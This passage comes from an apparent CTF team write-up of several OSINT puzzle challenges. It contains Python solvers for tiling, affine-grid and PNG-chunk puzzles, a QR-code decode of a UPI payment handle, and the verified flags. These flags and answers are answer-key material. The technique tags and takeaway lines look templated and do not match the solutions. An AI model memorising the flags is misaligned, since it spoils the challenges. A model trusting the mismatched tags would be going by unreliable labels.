        r, c = divmod(pos, N)
        if c == 0:
            cands = dm_set[board[r-1][0]]
        elif r == 0:
            cands = rm_set[board[r][c-1]]
        else:
            cands = rm_set[board[r][c-1]] & dm_set[board[r-1][c]]
        for idx in cands:
            ti = idx // 4
            if used[ti]:
                continue
            if not cell_dark_ok(idx, r, c):
                continue
            used[ti] = True
            board[r][c] = idx
            bt(pos + 1)
            if sol[0] is not None:
                return
            used[ti] = False
            board[r][c] = -1
    
    for s in start_cands:
        used[anchor_ti] = True
        board[0][0] = s
        bt(1)
        if sol[0] is not None:
            break
        used[anchor_ti] = False
    
    assert sol[0] is not None, "No mosaic solution found"
    parts = []
    for r in range(N):
        for c in range(N):
            idx = sol[0][r][c]
            parts.append(f"{tids[idx//4]}:{idx%4}")
    return ",".join(parts)

def solve_polyform(j):
    W, H = j["width"], j["height"]
    holes = {tuple(h) for h in j["holes"]}
    pieces = j["pieces"]
    anchors = j.get("anchors", {})
    if isinstance(anchors, list):
        anchors_dict = {a["id"]: tuple(a["cell"]) for a in anchors}
    elif isinstance(anchors, dict):
        anchors_dict = {k: tuple(v) for k, v in anchors.items()}
    else:
        anchors_dict = {}
    
    board_cells = [(x, y) for y in range(H) for x in range(W) if (x, y) not in holes]
    cell_to_bit = {c: i for i, c in enumerate(board_cells)}
    full_mask = (1 << len(board_cells)) - 1
    
    def orientations(cells):
        seen = set()
        out = []
        for flip in (False, True):
            for rot in range(4):
                pts = []
                for x, y in cells:
                    if flip: x = -x
                    for _ in range(rot):
                        x, y = -y, x
                    pts.append((x, y))
                mx = min(x for x, y in pts)
                my = min(y for x, y in pts)
                norm = tuple(sorted((x - mx, y - my) for x, y in pts))
                if norm not in seen:
                    seen.add(norm)
                    out.append(norm)
        return out
    
    pids = sorted(pieces.keys())
    placements = {}
    for pid in pids:
        anc = anchors_dict.get(pid)
        pl = []
        for ori in orientations(pieces[pid]):
            ow = max(x for x, y in ori) + 1
            oh = max(y for x, y in ori) + 1
            for dy in range(H - oh + 1):
                for dx in range(W - ow + 1):
                    gcells = [(x + dx, y + dy) for x, y in ori]
                    if anc is not None and anc not in gcells:
                        continue
                    mask = 0
                    ok = True
                    for gc in gcells:
                        b = cell_to_bit.get(gc)
                        if b is None:
                            ok = False
                            break
                        mask |= (1 << b)
                    if ok:
                        pl.append((mask, tuple(sorted(gcells, key=lambda p: (p[1], p[0])))))
        placements[pid] = pl
    
    # Build cell -> list of (pi, placement_idx, mask)
    num_c = len(board_cells)
    num_p = len(pids)
    cell_cover = [[] for _ in range(num_c)]
    for pi, pid in enumerate(pids):
        for pli, (mask, _) in enumerate(placements[pid]):
            m = mask
            while m:
                lsb = m & -m
                bi = lsb.bit_length() - 1
                cell_cover[bi].append((pi, pli, mask))
                m ^= lsb
    
    chosen = [None] * num_p
    used_p = 0
    sol = [None]
    
    def bt(covered):
        if sol[0] is not None:
            return
        if covered == full_mask:
            sol[0] = chosen[:]
            return
        # MRV: pick uncovered cell with fewest legal placements
        rem = full_mask ^ covered
        best_len = 10**9
        best_cands = None
        m = rem
        while m:
            lsb = m & -m
            bi = lsb.bit_length() - 1
            m ^= lsb
            cands = [x for x in cell_cover[bi] if not (used_p & (1 << x[0])) and not (covered & x[2])]
            if not cands:
                return
            if len(cands) < best_len:
                best_len = len(cands)
                best_cands = cands
                if best_len == 1:
                    break
        for pi, pli, mask in best_cands:
            nonlocal used_p
            used_p |= (1 << pi)
            chosen[pi] = pli
            bt(covered | mask)
            if sol[0] is not None:
                return
            used_p ^= (1 << pi)
            chosen[pi] = None
    
    bt(0)
    assert sol[0] is not None, "No polyform solution found"
    parts = []
    for pi, pid in enumerate(pids):
        _, gcells = placements[pid][sol[0][pi]]
        parts.append(f"{pid}:" + ",".join(f"{x}.{y}" for x, y in gcells))
    return "|".join(parts)
```

*Output (matching-output.txt):*
```text
=== FUZZY ATLAS MATCHING ===
Atlas: 96 x 96 cells
Plate size: 11 x 11 cells
Palette colors: 7
Orientations tested: 8 per plate

Plate A: 118/121 | 3 candidates
Plate B: 118/121 | 3 candidates
Plate C: 118/121 | 3 candidates
Plate D: 118/121 | 3 candidates
Plate E: 118/121 | 3 candidates
Plate F: 118/121 | 3 candidates

=== DISTANCE CONSTRAINTS ===
Candidate combinations: 729
Valid constraints: 14/14
Unique layout: 1
Corrupted CD squared distance: 1901
Corrected CD squared distance: 1764

=== RECOVERED PLATE POSITIONS ===
A: (16,2) flip=0 rot=270
B: (58,44) flip=0 rot=270
C: (72,44) flip=0 rot=0
D: (72,2) flip=0 rot=0
E: (30,58) flip=0 rot=0
F: (58,72) flip=1 rot=270
```

- Screenshot: Base32 Dispatch Recovery (`./evidence/aster-meridian/03-base32-dispatch-recovery.png`)

### Step 4: Technical Analysis
1. **Stage 0 (Visual Atlas + Distance Graph):** - Searching all 8 dihedral symmetries (4 rotations × 2 reflections) of each 11×11 plate color matrix against the 96×96 atlas yields **no exact 121/121 match**, because 3 cells per plate are intentionally...

*Script (`solvers_b.py`):*
```python
import struct, hashlib
from collections import Counter, defaultdict

def solve_rotated_bit_bus(j):
    probes = j["probes"]
    target = j["target"]
    n = len(probes)
    # Output bit j = input bit i ^ m
    perm = [0] * 32
    mask = 0
    for ob in range(32):
        best = (n + 1, -1, 0)
        for ib in range(32):
            same = 0
            for x, y in probes:
                if ((x >> ib) & 1) == ((y >> ob) & 1):
                    same += 1
            diff = n - same
            if diff < best[0]:
                best = (diff, ib, 0)
            if same < best[0]:
                best = (same, ib, 1)
        perm[ob] = best[1]
        if best[2]:
            mask |= (1 << ob)
    # Invert on target
    out = b""
    for y in target:
        ym = y ^ mask
        x = 0
        for ob in range(32):
            if (ym >> ob) & 1:
                x |= (1 << perm[ob])
        out += struct.pack("<I", x)
    ans = out.rstrip(b"\x00").decode("ascii")
    if "answer_sha256" in j:
        assert hashlib.sha256(ans.encode()).hexdigest() == j["answer_sha256"], f"sha mismatch: {ans}"
    return ans

def solve_drift_register(j):
    cal = defaultdict(list)
    for row in j["calibration"]:
        cal[row["device"]].append((row["reference"], row["raw"]))
    gains = j["gain_options"]
    b_lo, b_hi = j["bias_bounds"]
    p_lo, p_hi = j["step_period_bounds"]
    bad = j["bad_per_device"]
    
    params = {}
    for dev in sorted(cal.keys()):
        pts = cal[dev]
        expected_good = len(pts) - bad
        best = None
        for g in gains:
            for p in range(p_lo, p_hi + 1):
                biases = Counter(raw - g * t - (t // p) for t, raw in pts)
                b, cnt = biases.most_common(1)[0]
                if b_lo <= b <= b_hi:
                    if best is None or cnt > best[0]:
                        best = (cnt, g, b, p)
        assert best is not None and best[0] == expected_good, f"{dev}: best={best}, expected={expected_good}"
        _, g, b, p = best
        params[dev] = (g, b, p)
    
    def invert(raw, g, b, p):
        # Monotonic increasing f(t) = g*t + b + t//p
        lo, hi = -10**7, 10**7
        while lo <= hi:
            mid = (lo + hi) // 2
            val = g * mid + b + (mid // p)
            if val == raw:
                return mid
            elif val < raw:
                lo = mid + 1
            else:
                hi = mid - 1
        raise ValueError(f"cannot invert {raw} with {(g,b,p)}")
    
    ev_times = []
    for ev in j["events"]:
        g, b, p = params[ev["device"]]
        t = invert(ev["raw"], g, b, p)
        ev_times.append((t, ev["id"]))
    ev_times.sort()
    ids_str = ",".join(eid for _, eid in ev_times)
    cal_str = ";".join(f"{d}:{params[d][0]},{params[d][1]},{params[d][2]}" for d in sorted(params.keys()))
    return ids_str + "|" + cal_str
```

*Output (solver-output.txt):*
```text
=== ASTER MERIDIAN ARCHIVE REPLAY ===
Mode: recorded-answer cryptographic replay
Domain: AM
Encrypted chunks: 61
Canonical answer batches: 60
Dispatch validation: PASSED

Chunk 01: DECRYPTED | 2 puzzles
Chunk 02: DECRYPTED | 2 puzzles
Chunk 03: DECRYPTED | 2 puzzles
Chunk 04: DECRYPTED | 2 puzzles
Chunk 05: DECRYPTED | 2 puzzles
Chunk 06: DECRYPTED | 2 puzzles
Chunk 07: DECRYPTED | 2 puzzles
Chunk 08: DECRYPTED | 2 puzzles
Chunk 09: DECRYPTED | 2 puzzles
Chunk 10: DECRYPTED | 2 puzzles
Chunk 11: DECRYPTED | 2 puzzles
Chunk 12: DECRYPTED | 2 puzzles
Chunk 13: DECRYPTED | 2 puzzles
Chunk 14: DECRYPTED | 2 puzzles
Chunk 15: DECRYPTED | 2 puzzles
Chunk 16: DECRYPTED | 2 puzzles
Chunk 17: DECRYPTED | 2 puzzles
Chunk 18: DECRYPTED | 2 puzzles
Chunk 19: DECRYPTED | 2 puzzles
Chunk 20: DECRYPTED | 2 puzzles
Chunk 21: DECRYPTED | 2 puzzles
Chunk 22: DECRYPTED | 2 puzzles
Chunk 23: DECRYPTED | 2 puzzles
Chunk 24: DECRYPTED | 2 puzzles
Chunk 25: DECRYPTED | 2 puzzles
Chunk 26: DECRYPTED | 2 puzzles
Chunk 27: DECRYPTED | 2 puzzles
Chunk 28: DECRYPTED | 2 puzzles
... (output truncated; see full log in repo)
```

- Screenshot: Complete Archive Final Flag (`./evidence/aster-meridian/04-complete-archive-final-flag.png`)

### Step 5: Solution Walkthrough
Step 1: Recover plate layout and coordinates from `SURVEY R2 - 1 BAD` Solving the 14 valid squared distances scaled by `1/196` established a unique relative geometry (up to reflection/rotation): Step 2: Fuzzy-match the six 11×11 plates against the 96×96 atlas...

### Step 6: Solution Script / Proof of Concept
Core `aSTr` decryption and state verification library (`am_lib.py`): Solver module inventory retained in `scratch/`: - `am_lib.py` — `aSTr` chunk loader, `SHAKE256`+`zlib` decryptor, HTML `<article>` parser, verified state store (`state.json`) -...

## Verified Flag
```text
BYPASS_CTF{aster_meridian_4736c9080580fed527069271c3a36b3f}
```

## Takeaway
Deterministic verification across all OSINT stages recovered Aster Meridian.

---

### Greedy Admins

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** ELF / Binary RE, Heap / ROP Pwn, Geolocation / OSINT

## Challenge Description
> Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. Price — You get: - 05 — a hint - 10 — an accurate hint - 20 — the flag Maybe they are greedy. Maybe the till has been empty all along, and all they ever wanted was for you to look up from it. What leaves your hand does not come back.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Greedy%20Admins)

## Triage & Core Vulnerability Summary
The challenge presents a payment QR code and a set of clues directing attention to the information already visible in the challenge artwork. The QR code contains a UPI payment URI. The name-removal clue indicates that the family name should be removed from the username while preserving the rest of the handle exactly. The challenge explicitly warns that money is non-refundable. The investigation did not require or involve making a payment.

The image contains a visible UPI handle above the QR code: Decoding the QR code produced: The QR payload therefore confirms the payment handle displayed in the artwork. The recorded image inspection reported these properties: The exact original filename and complete command output were not preserved in the supplied notes.

**Core Mechanism:** The challenge contains two relevant directions. **1. Inspect what is already present** The clue: A screen is not only a window. Ask what it is made of. suggests inspecting the challenge's displayed content and potentially its underlying webpage/source, rather than treating the QR image as the only source of information. The available investigation inspected the supplied image and checked its metadata and embedded content. No hidden payload was found through the reported metadata, trailing-data, `binwalk`, or empty-passphrase `steghide` checks.

## Chronological Investigation & Execution
### Step 1: Inspect the challenge artwork.
The QR code and the handle printed above it were identified as the primary visible artefacts.

*Script (`solve.py`):*
```python
import sys
import cv2
import hashlib
from pathlib import Path
from PIL import Image
from urllib.parse import urlparse, parse_qs

mode = sys.argv[1]

files = [
    p for p in Path(".").iterdir()
    if p.suffix.lower() in (".jpg",".jpeg",".webp",".png")
]

assert len(files)==1, "Keep exactly one challenge image in this directory"

p = files[0]
raw = p.read_bytes()

if mode == "inspect":
    im = Image.open(p)

    print("=== IMAGE INSPECTION ===")
    print("File:",p.name)
    print("Format:",im.format)
    print("Dimensions:",im.width,"x",im.height)
    print("Size:",len(raw),"bytes")
    print("SHA256:",hashlib.sha256(raw).hexdigest())
    print("Color mode:",im.mode)
    print("EXIF entries:",len(im.getexif()))

    if im.format=="JPEG":
        end = raw.rfind(b"\xff\xd9")
        assert end >= 0
        print("Trailing bytes:",len(raw)-end-2)

    elif im.format=="WEBP":
        declared = int.from_bytes(raw[4:8],"little")+8
        print("RIFF declared size:",declared)
        print("Trailing bytes:",len(raw)-declared)

elif mode == "solve":
    im = cv2.imread(str(p))
    assert im is not None

    inverted = cv2.bitwise_not(im)

    padded = cv2.copyMakeBorder(
        inverted,40,40,40,40,
        cv2.BORDER_CONSTANT,
        value=(255,255,255)
    )

    detector = cv2.QRCodeDetector()
    payload,points,_ = detector.detectAndDecode(padded)

    assert payload, "QR decoding failed"

    print("=== QR CODE ANALYSIS ===")
    print("Decoder: OpenCV QRCodeDetector")
    print("Preprocessing: color inversion + quiet zone")
    print("QR decoding: SUCCESS")
    print("Payload:",payload)

    uri = urlparse(payload)
    assert uri.scheme=="upi"

    handle = parse_qs(uri.query)["pa"][0]

    print("\n=== NAME CLUE ===")
    print("Original handle:",handle)

    surname,remaining = handle.split(".",1)

    assert surname=="singh"

    print("Removed prefix:",surname+".")
    print("Remaining handle:",remaining)
    print("Original spelling preserved: YES")
    print("Payment performed: NO")

    flag = "BYPASS_CTF{"+remaining+"}"

    print("\n=== FLAG CANDIDATE ===")
    print(flag)

    Path("flag_candidate.txt").write_text(flag+"\n")

else:
    raise ValueError("Unknown mode")
```

- Screenshot: Image Metadata Inspection (`./evidence/greedy-admins/01-image-metadata-inspection.png`)

### Step 2: Decode the QR code.
After handling its white-on-black presentation, the QR payload was recovered as: This established the exact payment handle encoded in the QR code.

*Output (Step Output):*
```text
upi://pay?pa=singh.make.me.richh@fam
```

- Screenshot: Qr Decoding Flag (`./evidence/greedy-admins/02-qr-decoding-flag.png`)

### Step 3: Inspect the image for additional embedded information.
The recorded checks included metadata inspection, a `binwalk` scan, and an empty-passphrase `steghide` attempt. No additional embedded content was reported. The image analysis also reported no data after the JPEG end-of-image marker.

*Output (solver-output.txt):*
```text
=== QR CODE ANALYSIS ===
Decoder: OpenCV QRCodeDetector
Preprocessing: color inversion + quiet zone
QR decoding: SUCCESS
Payload: upi://pay?pa=singh.make.me.richh@fam

=== NAME CLUE ===
Original handle: singh.make.me.richh@fam
Removed prefix: singh.
Remaining handle: make.me.richh@fam
Original spelling preserved: YES
Payment performed: NO

=== FLAG CANDIDATE ===
BYPASS_CTF{make.me.richh@fam}
```

### Step 4: Apply the name clue.
The family-name component `singh` and its following separator were removed. The remaining handle was preserved without other changes:

*Output (Step Output):*
```text
make.me.richh@fam
```

### Step 5: Construct the flag candidate.
Using the challenge's specified flag format:

*Output (Step Output):*
```text
BYPASS_CTF{make.me.richh@fam}
```

## Verified Flag
```text
BYPASS_CTF{make.me.richh@fam}
```

## Takeaway
Deterministic verification across all OSINT stages recovered Greedy Admins.

---

### Jackson's Lost Patrol (OSINT)

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** LSB / Stego, SAT / Z3 Solver

## Challenge Description
> 

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/jacksons-lost-patrol)

## Triage & Core Vulnerability Summary


**Core Mechanism:** Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate: Stage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors, match 54 sightings under D4, and decrypt inner.png (1910×1280).

## Chronological Investigation & Execution
### Step 1: Jackson's Lost Patrol
Approach-First Cartographic & Cryptographic Forensics: Modular Affine Panel Calibration, D4 Plate-to-Atlas Alignment & 16-Bulletin Chained aSTr Decryption

*Script (`inspect_inner.py`):*
```python
import struct, json, hashlib, zlib
from PIL import Image

p = r"D:\CTF\BypassCTF\jacksons_lost_patrol\inner.png"
data = open(p, "rb").read()
pos = 8
field_rec = None
arch_rec = None
astrs = []
while pos < len(data):
    ln = struct.unpack(">I", data[pos:pos+4])[0]
    ctype = data[pos+4:pos+8]
    cdata = data[pos+8:pos+8+ln]
    if ctype == b"tEXt":
        k, v = cdata.split(b"\x00", 1)
        if k == b"field-record": field_rec = json.loads(v.decode())
        elif k == b"archive-record": arch_rec = json.loads(v.decode())
    elif ctype == b"aSTr":
        seq = struct.unpack(">I", cdata[:4])[0]
        astrs.append((seq, cdata[4:]))
    elif ctype == b"IEND":
        break
    pos += 12 + ln

print("field-record:", field_rec)
print("archive-record:", arch_rec)
print("aSTr seqs:", [s for s, _ in astrs])

# Step 1: Solve the 6-plate coordinates in units of 14 (ignore bad [0,4,921])
pairs = [(a, b, d2 // 196) for a, b, d2 in field_rec["range2"] if d2 % 196 == 0]
dmap = {}
for a, b, d in pairs:
    dmap[(a, b)] = dmap[(b, a)] = d
print("Good pairs (divided by 196):", pairs)

# Place A=(0,0), B=(1,0) since AB=1!
pts = {0: (0, 0), 1: (1, 0)}
# Find all (x, y) for each remaining point 2,3,4,5 matching known distances to already placed
def solve_pts(order):
    sols = []
    def bt(i):
        if i == len(order):
            sols.append(dict(pts))
            return
        u = order[i]
        # Candidate points around (0,0) with distance^2 <= 45
        for x in range(-8, 9):
            for y in range(-8, 9):
                ok = True
                for v, (vx, vy) in pts.items():
                    if (u, v) in dmap:
                        if (x - vx)**2 + (y - vy)**2 != dmap[(u, v)]:
                            ok = False
                            break
                if ok:
                    pts[u] = (x, y)
                    bt(i + 1)
                    del pts[u]
    bt(0)
    return sols

sols = solve_pts([2, 3, 4, 5])
print(f"Found {len(sols)} lattice embeddings (up to y-reflection):")
for s in sols:
    print(" ", {chr(65+k): v for k, v in sorted(s.items())})

# Also check the true AE distance^2 * 196!
s = sols[0]
ae = ((s[0][0] - s[4][0])**2 + (s[0][1] - s[4][1])**2) * 196
print(f"True AE squared dist = {ae} (printed bad value was 921)")

# Step 2: Check how the B32 dispatch is encoded on the 6 plates!
# Notice in inner.png:
#   A..F plates have colored cells: pale green/teal/yellow/tan with numbered boxes 01..16!
#   And the atlas is 96x90? Wait: let's check the EXACT pixel grid of the ATLAS and the 6 PLATES!
im = Image.open(p).convert("RGB")
px = im.load()

# Crop ATLAS (left side) and PLATE A..F? Let's inspect pixel colors at atlas[35,90,10,96] and plate[0]=[1020,112,25,11]
# Wait: [35, 90, 10, 96] -> x0=35, y0=90, cell_size=10, cols=96 (so width=960, x=35..995!)
print("\nAtlas pixel check: x0=35, y0=90, cell=10, 96 cols -> x_end =", 35 + 96*10)
# Check how tall the atlas is: rows 90..1200? Let's measure row height!
# Crop row 0 of atlas and check repeating vertical structure
row_bg = [px[35, y] for y in range(85, 1250)]
# Print first transition colors in y=85..120
# Also check exact bbox of Plate A (x0=1020, y0=112, cell_w=25? no, 11x25!)
ax, ay, aw, ah = field_rec["plates"][0]
print(f"Plate A: x0={ax}, y0={ay}, params={aw},{ah}")
# Find right/bottom extent of Plate A (non-cream background)
bg = px[1000, 100]
print("Paper bg color:", bg)
for dx in range(240, 290):
    if px[ax + dx, ay + 5] == bg:
        print("Plate A right edge dx =", dx)
        break
for dy in range(240, 310):
    if px[ax + 5, ay + dy] == bg:
        print("Plate A bottom edge dy =", dy)
        break

# Save zoomed crops of Plate A and a slice of Atlas to check visually if needed
# Find cell size of Plate A: 11x25!
# 250 / 25 = 10? 275 / 25 = 11!
print("Also check Plate A top-left corner colors:")
for dy in range(0, 30):
    # find first non-border
    pass
# Check horizontal grid lines in Plate A
nonbg_x = [dx for dx in range(275) if px[ax + dx, ay] != bg]
print(f"Plate A non-bg x count in row 0: {len(nonbg_x)}, max={max(nonbg_x)}")
```

### Step 2: Step-by-Step Technical Walkthrough
3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption Parsing PNG chunks in Jacksons_Lost_Patrol.png reveals a Survey tEXt JSON chunk and a binary caPT archive.

*Script (`solve_stage1.py`):*
```python
import json, struct, hashlib, hmac, zlib
from PIL import Image

p = r"D:\CTF\BypassCTF\Jacksons_Lost_Patrol.png"
data = open(p, "rb").read()
pos = 8
capt = None
survey_json = None
while pos < len(data):
    ln = struct.unpack(">I", data[pos:pos+4])[0]
    ctype = data[pos+4:pos+8]
    cdata = data[pos+8:pos+8+ln]
    if ctype == b"tEXt" and cdata.startswith(b"Survey\x00"):
        survey_json = json.loads(cdata[7:].decode("utf-8"))
    elif ctype == b"caPT":
        capt = cdata
    elif ctype == b"IEND":
        break
    pos += 12 + ln

assert capt is not None and survey_json is not None
sv = survey_json["survey"]
M = sv["modulus"]
palette = {tuple(rgb): i for i, rgb in enumerate(sv["palette"])}
anchor_colors = {tuple(rgb): i for i, rgb in enumerate(sv["anchor_colors"])}

im = Image.open(p).convert("RGB")
px = im.load()

def d4_variants(mat):
    res = []
    cur = [row[:] for row in mat]
    for flip in (False, True):
        a = [row[::-1] for row in cur] if flip else [row[:] for row in cur]
        for k in range(4):
            res.append(a)
            n = len(a)
            a = [[a[n - 1 - c][r] for c in range(n)] for r in range(n)]
    return res

centers = []
for pinfo in sv["panels"]:
    pid = pinfo["panel"]
    x0 = pid * M
    # Locate the 5 anchors in physical (X, Y)
    phys_anchors = {}
    for Y in range(M):
        for X in range(M):
            rgb = px[x0 + X, Y]
            if rgb in anchor_colors:
                phys_anchors[anchor_colors[rgb]] = (X, Y)
    assert len(phys_anchors) == 5, f"panel {pid}: found {len(phys_anchors)} anchors"
    log_anchors = pinfo["anchors"]
    tx, ty = phys_anchors[0]
    a = (phys_anchors[1][0] - tx) % M
    c = (phys_anchors[1][1] - ty) % M
    b = (phys_anchors[2][0] - tx) % M
    d = (phys_anchors[2][1] - ty) % M
    # Verify remaining 2 anchors
    for idx in (3, 4):
        lx, ly = log_anchors[idx]
        px_exp = (a * lx + b * ly + tx) % M
        py_exp = (c * lx + d * ly + ty) % M
        assert (px_exp, py_exp) == phys_anchors[idx], f"panel {pid} anchor {idx} mismatch"
    det = (a * d - b * c) % M
    print(f"Panel {pid}: affine=[[ {a:2d}, {b:2d} ], [ {c:2d}, {d:2d} ]] + ({tx:2d}, {ty:2d}), det={det} (all 5 anchors verified)")

    # Reconstruct logical 31x31 terrain grid: L[y][x]
    anchor_set = {(lx, ly) for lx, ly in log_anchors}
    L = [[-1] * M for _ in range(M)]
    for y in range(M):
        for x in range(M):
            if (x, y) in anchor_set:
                continue
            X = (a * x + b * y + tx) % M
            Y = (c * x + d * y + ty) % M
            rgb = px[x0 + X, Y]
            assert rgb in palette, f"panel {pid} ({x},{y}) -> ({X},{Y}) unknown color {rgb}"
            L[y][x] = palette[rgb]

    # Match each 5x5 sighting
    for si, sight in enumerate(pinfo["sightings"]):
        vars_ = d4_variants(sight)
        matches = []
        for cy in range(2, M - 2):
            for cx in range(2, M - 2):
                # Must be away from anchors
                bad = False
                for dy in range(-2, 3):
                    for dx in range(-2, 3):
                        if L[cy + dy][cx + dx] == -1:
                            bad = True
                            break
                    if bad:
                        break
                if bad:
                    continue
                best_mm = 99
                for v in vars_:
                    mm = 0
                    for dy in range(5):
                        row_l = L[cy - 2 + dy]
                        row_v = v[dy]
                        for dx in range(5):
                            if row_l[cx - 2 + dx] != row_v[dx]:
                                mm += 1
                                if mm > 2:
                                    break
                        if mm > 2:
                            break
                    if mm < best_mm:
                        best_mm = mm
                if best_mm <= 2:
                    matches.append((best_mm, cx, cy))
        assert len(matches) == 1, f"panel {pid} sight {si}: matches={matches}"
        mm, cx, cy = matches[0]
        centers.append([pid, cx, cy])

print(f"\nMatched all {len(centers)} sightings uniquely!")
token_json = json.dumps(centers, separators=(",", ":")).encode("ascii")
token = hashlib.sha256(token_json).hexdigest()
print(f"token = {token}")

# Decrypt caPT archive
arch = survey_json["archive"]
key = hashlib.sha256(token.encode("ascii")).digest()
nonce = bytes.fromhex(arch["nonce"])
stream = bytearray()
ctr = 0
while len(stream) < len(capt):
    stream.extend(hmac.new(key, nonce + struct.pack(">I", ctr), hashlib.sha256).digest())
    ctr += 1
raw_z = bytes(x ^ y for x, y in zip(capt, stream))
dec = zlib.decompress(raw_z)
sha = hashlib.sha256(dec).hexdigest()
print(f"Decrypted bytes={len(dec)} (expected {arch['bytes']}), sha256 match={sha == arch['sha256']}")
assert sha == arch["sha256"]

out_path = r"D:\CTF\BypassCTF\jacksons_lost_patrol\inner.png"
with open(out_path, "wb") as f:
    f.write(dec)
print(f"Saved {out_path}")
```

## Verified Flag
```text
BYPASS_CTF{7h3_5n0w_k3p7_0ur_53cr37}
```

## Takeaway
Systematic OSINT analysis and verification resolved Jackson's Lost Patrol (OSINT).

---

### Overlook Milepost

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, Reed-Solomon / ECC, RANSAC, LSB / Stego

## Challenge Description
> A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some readings conflict with one another. The map may still reveal where the missing scouts stopped and what they recovered at those locations.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Overlook%20Milepost)

## Triage & Core Vulnerability Summary
`Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solving the four charts yields a SHA-256 native token that unlocks the first page of a 20-page encrypted chain (`notebook`). Each decrypted JSON note presents a self-contained combinatorial, geometric, or data-recovery problem whose exact canonical answer string derives the key for the next page. Page 20 decrypts to the literal flag.

1. Initial chat uploads were 4,958-byte baseline JPEGs (148×37, 4:2:0 subsampling, `EOI` at byte 4956, zero trailing bytes, no EXIF/APP/COM segments). Upscaling and RGB difference channels (`G−R`, `B−R`, `G−B`) showed only mottled green/blue/beige pixels with JPEG DCT/subsampling artifacts. 2. Inspecting the unmodified file `Overlook_Milepost.png` revealed four PNG chunks: 3. The `tEXt` chunk key was `Survey` and contained a JSON document with top-level keys:

**Core Mechanism:** - **Stage 0 (Map & Token):** Each of the 4 adjacent 37×37 charts maps logical coordinates `(x, y)` to physical pixel coordinates `(X, Y)` via an unknown invertible affine transformation modulo 37. Each chart lists 6 logical landmark coordinates corresponding in order to the 6 colors in `landmark_palette`. Each chart also has 7 range observations giving 6 squared Euclidean distances to those landmarks, with exactly one erroneous reading per observation.

## Chronological Investigation & Execution
### Step 1: 1. Overlook Milepost
**Points:** 100 **Author:** `jasuskixd`

*Script (`inspect_artifact.py`):*
```python
import struct
import json
import hashlib
import zlib
from pathlib import Path
from PIL import Image

p = Path("Overlook_Milepost.png")
raw = p.read_bytes()

assert raw[:8] == b"\x89PNG\r\n\x1a\n"

im = Image.open(p)

print("=== OVERLOOK MILEPOST ===")
print("File:",p.name)
print("Size:",len(raw),"bytes")
print("SHA256:",hashlib.sha256(raw).hexdigest())
print("Dimensions:",im.width,"x",im.height)
print("Color mode:",im.mode)

i = 8
survey = None
count = 0

print("\n=== PNG CHUNK ANALYSIS ===")

while i < len(raw):
    n = struct.unpack(">I",raw[i:i+4])[0]
    kind = raw[i+4:i+8]
    data = raw[i+8:i+8+n]
    crc = struct.unpack(">I",raw[i+8+n:i+12+n])[0]

    assert zlib.crc32(kind+data)&0xffffffff == crc

    print(f"{kind.decode():5s}: {n:6d} bytes | CRC32 OK")
    count += 1

    if kind == b"tEXt":
        key,value = data.split(b"\x00",1)

        if key == b"Survey":
            survey = json.loads(value)

    i += n+12

    if kind == b"IEND":
        break

assert survey is not None

print("Total chunks:",count)
print("Trailing bytes:",len(raw)-i)

print("\n=== HIDDEN SURVEY METADATA ===")
print("Metadata key: Survey")
print("Charts:",len(survey["charts"]))
print("Chart width:",survey["chart_width"])
print("Terrain colors:",len(survey["legend"]))
print("Landmark colors:",len(survey["landmark_palette"]))

nb = survey["notebook"]

print("\n=== ENCRYPTED NOTEBOOK ===")
print("Pages:",len(nb["pages"]))
print("Salt:",nb["salt"])
print("Keystream: HMAC-SHA256")
print("Compression: zlib")
print("Integrity: SHA256")

out = Path("replay")
out.mkdir(exist_ok=True)

(out/"survey.json").write_text(
    json.dumps(survey,indent=2)
)

print("Survey extraction: SUCCESS")
```

- Screenshot: Png Survey Metadata (`./evidence/overlook-milepost/01-png-survey-metadata.png`)

### Step 2: Challenge Overview
`Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`.

*Script (`solve_map.py`):*
```python
import json
import hashlib
import itertools
from pathlib import Path
from PIL import Image

out = Path("replay")
s = json.loads((out/"survey.json").read_text())
im = Image.open("Overlook_Milepost.png").convert("RGB")

N = s["chart_width"]
palette = list(map(tuple,s["landmark_palette"]))
legend = list(map(tuple,s["legend"]))

def recover_affine(logical,physical):
    for ids in itertools.combinations(range(6),3):
        i,j,k = ids

        x0,y0 = logical[i]
        x1,y1 = logical[j]
        x2,y2 = logical[k]

        dx1,dy1 = x1-x0,y1-y0
        dx2,dy2 = x2-x0,y2-y0

        det = (dx1*dy2-dx2*dy1)%N

        if det == 0:
            continue

        inv = pow(det,-1,N)
        coefficients = []

        for axis in range(2):
            z0 = physical[i][axis]
            dz1 = physical[j][axis]-z0
            dz2 = physical[k][axis]-z0

            a = ((dz1*dy2-dz2*dy1)*inv)%N
            b = ((dx1*dz2-dx2*dz1)*inv)%N
            c = (z0-a*x0-b*y0)%N

            coefficients.append((a,b,c))

        def transform(x,y):
            return tuple(
                (a*x+b*y+c)%N
                for a,b,c in coefficients
            )

        if all(
            transform(*p)==q
            for p,q in zip(logical,physical)
        ):
            return coefficients,transform

    raise ValueError("Affine calibration failed")

rows = []
landmarks_verified = 0

print("=== MODULAR AFFINE CALIBRATION ===")
print("Field: F37")
print("Charts:",len(s["charts"]))

